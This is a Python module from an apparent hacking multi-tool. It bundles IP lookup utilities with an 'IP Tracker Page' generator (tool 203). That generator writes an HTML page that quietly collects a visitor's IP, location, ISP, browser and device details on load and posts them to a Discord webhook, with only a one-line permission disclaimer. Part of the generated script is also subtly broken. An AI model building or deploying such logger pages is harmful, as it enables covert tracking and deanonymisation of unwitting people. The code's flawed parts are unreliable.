"""SonyGo IP Intel module — tools 201-210."""
import os
import re
import json
import socket
import ipaddress
import urllib.parse
from datetime import datetime

import requests

_h = {}
_TAB_IDX = 18

def register(helpers, tab_idx=18):
    global _h, _TAB_IDX
    _h = helpers
    _TAB_IDX = tab_idx

def _ask(*a, **k):
    return _h["ask"](*a, **k)

def _notify(*a, **k):
    return _h["notify"](*a, **k)

def _card(*a, **k):
    return _h["result_card"](*a, **k)

def _header(tab, title, icon):
    return _h["feature_header"](tab, title, icon)

def _back():
    return _h["back_option"]()

def _panel(items):
    return _h["feature_panel"](_TAB_IDX, items)

def _run_tab(opt, titles, handlers):
    if opt in titles:
        _header("IP INTEL", titles[opt][0], titles[opt][1])
    while True:
        fn = handlers.get(opt)
        if fn:
            try:
                fn()
            except Exception as e:
                print(_notify("err", str(e)))
        if _back():
            break

def _fetch_public_ip():
    services = [
        ("ipify", "https://api.ipify.org?format=json", lambda r: r.json().get("ip")),
        ("ipify64", "https://api64.ipify.org?format=json", lambda r: r.json().get("ip")),
        ("icanhazip", "https://icanhazip.com", lambda r: r.text.strip()),
        ("ifconfig.me", "https://ifconfig.me/ip", lambda r: r.text.strip()),
    ]
    headers = {"User-Agent": "SonyGo-IP/11.0"}
    for name, url, parser in services:
        try:
            r = requests.get(url, timeout=6, headers=headers)
            if r.status_code == 200:
                ip = parser(r)
                if ip and _valid_ip(ip):
                    return ip, name
        except Exception:
            continue
    try:
        return socket.gethostbyname(socket.gethostname()), "local fallback"
    except OSError:
        return None, None

def _valid_ip(value):
    try:
        ipaddress.ip_address(value.strip())
        return True
    except ValueError:
        return False

def _geo_lookup(ip):
    r = requests.get(
        f"http://ip-api.com/json/{ip}?fields=status,message,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,proxy,hosting,query",
        timeout=8,
    )
    return r.json()

IP_TITLES = {
    "201": ("My Public IP", "🌍"),
    "202": ("IP Geolocation", "📍"),
    "203": ("IP Tracker Page", "🔗"),
    "204": ("Email Header IPs", "📧"),
    "205": ("VPN / Proxy Check", "🛡️"),
    "206": ("Reverse IP Lookup", "🔁"),
    "207": ("IP WHOIS / ASN", "📋"),
    "208": ("Batch IP Lookup", "📊"),
    "209": ("Local Network Info", "🏠"),
    "210": ("Webhook IP Ping", "📡"),
}

def ip_features():
    return _panel([
        ("201", "🌍", "My Public IP", "Detect your public IP via multiple services"),
        ("202", "📍", "IP Geolocation", "Country, city, ISP, coords, timezone"),
        ("203", "🔗", "IP Tracker Page", "Build HTML page that logs visitor IP to webhook"),
        ("204", "📧", "Email Header IPs", "Extract IPs from email Received headers"),
        ("205", "🛡️", "VPN / Proxy Check", "Detect VPN, proxy, Tor, hosting IP"),
        ("206", "🔁", "Reverse IP Lookup", "Domains sharing the same host IP"),
        ("207", "📋", "IP WHOIS / ASN", "Org, ASN, netblock for an IP"),
        ("208", "📊", "Batch IP Lookup", "Geolocate many IPs at once"),
        ("209", "🏠", "Local Network Info", "Hostname, local IPs, interfaces"),
        ("210", "📡", "Webhook IP Ping", "Send your IP to a Discord webhook now"),
    ])

def _ip201():
    print(_notify("info", "Querying public IP services..."))
    ip, source = _fetch_public_ip()
    if not ip:
        print(_notify("err", "Could not resolve public IP"))
        return
    rows = [("Public IP", ip), ("Source", source)]
    try:
        geo = _geo_lookup(ip)
        if geo.get("status") == "success":
            rows.extend([
                ("Country", f"{geo.get('country', '?')} ({geo.get('countryCode', '?')})"),
                ("City", geo.get("city", "?")),
                ("ISP", geo.get("isp", "?")),
                ("Timezone", geo.get("timezone", "?")),
            ])
    except Exception:
        pass
    _card("Your Public IP", rows)

def _ip202():
    ip = _ask("IP address (blank = yours)", "📍")
    if not ip:
        ip, _ = _fetch_public_ip()
        if not ip:
            print(_notify("err", "Could not detect IP"))
            return
    if not _valid_ip(ip):
        print(_notify("err", "Invalid IP address"))
        return
    try:
        d = _geo_lookup(ip)
        if d.get("status") != "success":
            print(_notify("err", d.get("message", "Lookup failed")))
            return
        maps = f"https://www.google.com/maps?q={d.get('lat')},{d.get('lon')}"
        _card(f"Geolocation — {ip}", [
            ("Country", f"{d.get('country', '?')} ({d.get('countryCode', '?')})"),
            ("Region", d.get("regionName", "?")),
            ("City", d.get("city", "?")),
            ("ZIP", d.get("zip", "?") or "N/A"),
            ("Coordinates", f"{d.get('lat')}, {d.get('lon')}"),
            ("Timezone", d.get("timezone", "?")),
            ("ISP", d.get("isp", "?")),
            ("Org", d.get("org", "?")),
            ("ASN", d.get("as", "?")),
            ("Proxy", "Yes" if d.get("proxy") else "No"),
            ("Hosting/Datacenter", "Yes" if d.get("hosting") else "No"),
            ("Maps", maps),
        ])
    except Exception as e:
        print(_notify("err", f"Lookup failed: {e}"))

def _ip203():
    webhook = _ask("Discord webhook URL", "🔗")
    if not webhook:
        print(_notify("err", "Webhook URL required"))
        return
    title = _ask("Page title", "📝") or "SonyGo IP Logger"
    out_name = _ask("Output filename", "💾") or "ip_tracker.html"
    if not out_name.endswith(".html"):
        out_name += ".html"
    safe_title = title.replace('"', "'")
    safe_hook = webhook.replace("\\", "\\\\").replace('"', '\\"')
    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>{safe_title}</title>
  <style>
    body {{ font-family: system-ui, sans-serif; background: #0f1117; color: #e8eaed; display: flex;
           align-items: center; justify-content: center; min-height: 100vh; margin: 0; }}
    .card {{ background: #1a1d27; border: 1px solid #2d3142; border-radius: 12px; padding: 2rem; max-width: 420px; text-align: center; }}
    h1 {{ font-size: 1.25rem; margin: 0 0 .5rem; }}
    p {{ color: #9aa0a6; font-size: .9rem; }}
  </style>
</head>
<body>
  <div class="card">
    <h1>{safe_title}</h1>
    <p>Loading...</p>
  </div>
  <script>
    (async function() {{
      const webhook = "{safe_hook}";
      let ip = "unknown", geo = {{}};
      try {{
        const r = await fetch("https://api.ipify.org?format=json");
        const j = await r.json();
        ip = j.ip || "unknown";
        try {{
          const g = await fetch("http://ip-api.com/json/" + ip + "?fields=country,city,isp,lat,lon");
          geo = await g.json();
        }} catch (e) {{}}
      }} catch (e) {{}}
      const ua = navigator.userAgent;
      const platform = navigator.platform || "unknown";
      const lang = navigator.language || "unknown";
      const screen = screen.width + "x" + screen.height;
      const payload = {{
        content: "📍 **IP Logger Hit**\\nIP: `" + ip + "`",
        embeds: [{{
          title: "Visitor captured",
          color: 5814783,
          fields: [
            {{ name: "IP", value: "`" + ip + "`", inline: true }},
            {{ name: "Country", value: geo.country || "?", inline: true }},
            {{ name: "City", value: geo.city || "?", inline: true }},
            {{ name: "ISP", value: geo.isp || "?", inline: false }},
            {{ name: "Platform", value: platform, inline: true }},
            {{ name: "Language", value: lang, inline: true }},
            {{ name: "Screen", value: screen, inline: true }},
            {{ name: "User-Agent", value: ua.slice(0, 200), inline: false }},
          ],
          timestamp: new Date().toISOString(),
        }}],
      }};
      try {{
        await fetch(webhook, {{ method: "POST", headers: {{ "Content-Type": "application/json" }}, body: JSON.stringify(payload) }});
        document.querySelector("p").textContent = "Done.";
      }} catch (e) {{
        document.querySelector("p").textContent = "Could not reach webhook.";
      }}
    }})();
  </script>
</body>
</html>"""
    out_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), out_name)
    with open(out_path, "w", encoding="utf-8") as f:
        f.write(html)
    _card("IP Tracker Page", [
        ("File", out_path),
        ("Webhook", webhook[:60] + ("..." if len(webhook) > 60 else "")),
        ("Usage", "Host the HTML file or send the link — opens log visitor IP"),
        ("Note", "Only use on systems you own or have permission to test"),
    ])

def _ip204():
    raw = _ask("Paste email headers", "📧")
    if not raw:
        print(_notify("err", "Headers required"))
        return
    ip_pattern = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
    found = []
    for line in raw.splitlines():
        if "received:" in line.lower() or ip_pattern.search(line):
            for match in ip_pattern.findall(line):
                if match not in {x[1] for x in found} and not match.startswith(("127.", "0.", "10.", "192.168.")):
                    found.append((line.strip()[:80], match))
    if not found:
        print(_notify("warn", "No public IPs found in headers"))
        return
    rows = []
    for i, (ctx, ip) in enumerate(found[:15], 1):
        rows.append((f"#{i}", f"{ip}  ←  {ctx[:50]}"))
    _card("Extracted IPs", rows)

def _ip205():
    ip = _ask("IP address", "🛡️")
    if not ip or not _valid_ip(ip):
        print(_notify("err", "Valid IP required"))
        return
    try:
        d = _geo_lookup(ip)
        if d.get("status") != "success":
            print(_notify("err", d.get("message", "Lookup failed")))
            return
        is_proxy = bool(d.get("proxy"))
        is_hosting = bool(d.get("hosting"))
        risk = "High" if (is_proxy or is_hosting) else "Low"
        flags = []
        if is_proxy:
            flags.append("Proxy/VPN")
        if is_hosting:
            flags.append("Hosting/Datacenter")
        if not flags:
            flags.append("Residential / clean signal")
        _card(f"VPN/Proxy Check — {ip}", [
            ("Risk", risk),
            ("Proxy/VPN", "Detected" if is_proxy else "Not detected"),
            ("Hosting IP", "Yes" if is_hosting else "No"),
            ("ISP", d.get("isp", "?")),
            ("Org", d.get("org", "?")),
            ("Country", d.get("country", "?")),
            ("Flags", ", ".join(flags)),
        ])
    except Exception as e:
        print(_notify("err", str(e)))

def _ip206():
    ip = _ask("IP address", "🔁")
    if not ip or not _valid_ip(ip):
        print(_notify("err", "Valid IP required"))
        return
    print(_notify("info", f"Reverse lookup for {ip}..."))
    try:
        r = requests.get(
            f"https://api.hackertarget.com/reverseiplookup/?q={ip}",
            timeout=12,
            headers={"User-Agent": "SonyGo-IP/11.0"},
        )
        text = r.text.strip()
        if "error" in text.lower()[:40] or "API count" in text:
            print(_notify("warn", text[:120]))
            return
        domains = [d.strip() for d in text.splitlines() if d.strip()]
        if not domains:
            print(_notify("warn", "No domains found on this IP"))
            return
        _card(f"Reverse IP — {ip}", [(str(i + 1), d) for i, d in enumerate(domains[:25])])
        if len(domains) > 25:
            print(_notify("info", f"Showing 25 of {len(domains)} domains"))
    except Exception as e:
        print(_notify("err", str(e)))

def _ip207():
    ip = _ask("IP address", "📋")
    if not ip or not _valid_ip(ip):
        print(_notify("err", "Valid IP required"))
        return
    print(_notify("info", "Fetching WHOIS data..."))
    try:
        r = requests.get(
            f"https://api.hackertarget.com/ipwhois/?q={ip}",
            timeout=12,
            headers={"User-Agent": "SonyGo-IP/11.0"},
        )
        text = r.text.strip()
        if "error" in text.lower()[:30]:
            d = _geo_lookup(ip)
            if d.get("status") == "success":
                _card(f"IP WHOIS — {ip}", [
                    ("ASN", d.get("as", "?")),
                    ("Org", d.get("org", "?")),
                    ("ISP", d.get("isp", "?")),
                    ("Country", d.get("country", "?")),
                ])
            else:
                print(_notify("err", text[:120]))
            return
        rows = []
        for line in text.splitlines()[:18]:
            if ":" in line:
                k, v = line.split(":", 1)
                rows.append((k.strip(), v.strip()[:80]))
            elif line.strip():
                rows.append(("Info", line.strip()[:80]))
        _card(f"IP WHOIS — {ip}", rows or [("Result", text[:200])])
    except Exception as e:
        print(_notify("err", str(e)))

def _ip208():
    raw = _ask("IPs (comma or space separated)", "📊")
    if not raw:
        print(_notify("err", "At least one IP required"))
        return
    ips = [p.strip() for p in re.split(r"[,\\s]+", raw) if p.strip()]
    ips = [ip for ip in ips if _valid_ip(ip)][:20]
    if not ips:
        print(_notify("err", "No valid IPs found"))
        return
    rows = []
    for ip in ips:
        try:
            d = _geo_lookup(ip)
            if d.get("status") == "success":
                loc = f"{d.get('city', '?')}, {d.get('countryCode', '?')}"
                rows.append((ip, f"{loc} · {d.get('isp', '?')[:40]}"))
            else:
                rows.append((ip, "Lookup failed"))
        except Exception:
            rows.append((ip, "Error"))
    _card(f"Batch Lookup ({len(rows)} IPs)", rows)

def _ip209():
    hostname = socket.gethostname()
    rows = [("Hostname", hostname)]
    try:
        rows.append(("FQDN", socket.getfqdn()))
    except Exception:
        pass
    local_ips = set()
    try:
        local_ips.add(socket.gethostbyname(hostname))
    except OSError:
        pass
    try:
        for info in socket.getaddrinfo(hostname, None):
            addr = info[4][0]
            if ":" not in addr:
                local_ips.add(addr)
    except OSError:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ips.add(s.getsockname()[0])
        s.close()
    except OSError:
        pass
    pub, src = _fetch_public_ip()
    for ip in sorted(local_ips):
        rows.append(("Local IP", ip))
    if pub:
        rows.append(("Public IP", f"{pub} ({src})"))
    rows.append(("Time", datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
    _card("Local Network", rows)

def _ip210():
    webhook = _ask("Discord webhook URL", "📡")
    if not webhook:
        print(_notify("err", "Webhook URL required"))
        return
    print(_notify("info", "Sending IP ping to webhook..."))
    ip, source = _fetch_public_ip()
    if not ip:
        print(_notify("err", "Could not detect public IP"))
        return
    geo = {}
    try:
        geo = _geo_lookup(ip)
    except Exception:
        pass
    loc = "Unknown"
    if geo.get("status") == "success":
        loc = f"{geo.get('city', '?')}, {geo.get('country', '?')}"
    payload = {
        "content": f"📡 **SonyGo IP Ping** from `{socket.gethostname()}`",
        "embeds": [{
            "title": "IP Report",
            "color": 3447003,
            "fields": [
                {"name": "IP", "value": f"`{ip}`", "inline": True},
                {"name": "Source", "value": source, "inline": True},
                {"name": "Location", "value": loc, "inline": True},
                {"name": "ISP", "value": geo.get("isp", "?")[:80], "inline": False},
                {"name": "Time", "value": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "inline": True},
            ],
        }],
    }
    try:
        r = requests.post(webhook, json=payload, timeout=12)
        if r.status_code in (200, 204):
            _card("Webhook Sent", [
                ("IP", ip),
                ("Location", loc),
                ("HTTP", str(r.status_code)),
            ])
        else:
            print(_notify("err", f"Webhook failed (HTTP {r.status_code})"))
    except Exception as e:
        print(_notify("err", str(e)))

IP_HANDLERS = {str(i): globals()[f"_ip{i}"] for i in range(201, 211)}

def run_ip_feature(opt):
    _run_tab(opt, IP_TITLES, IP_HANDLERS)

IP_PAGE = {"name": "IP INTEL", "features": ip_features, "run": run_ip_feature}

TOOL_ROUTES = [(i, run_ip_feature) for i in range(201, 211)]
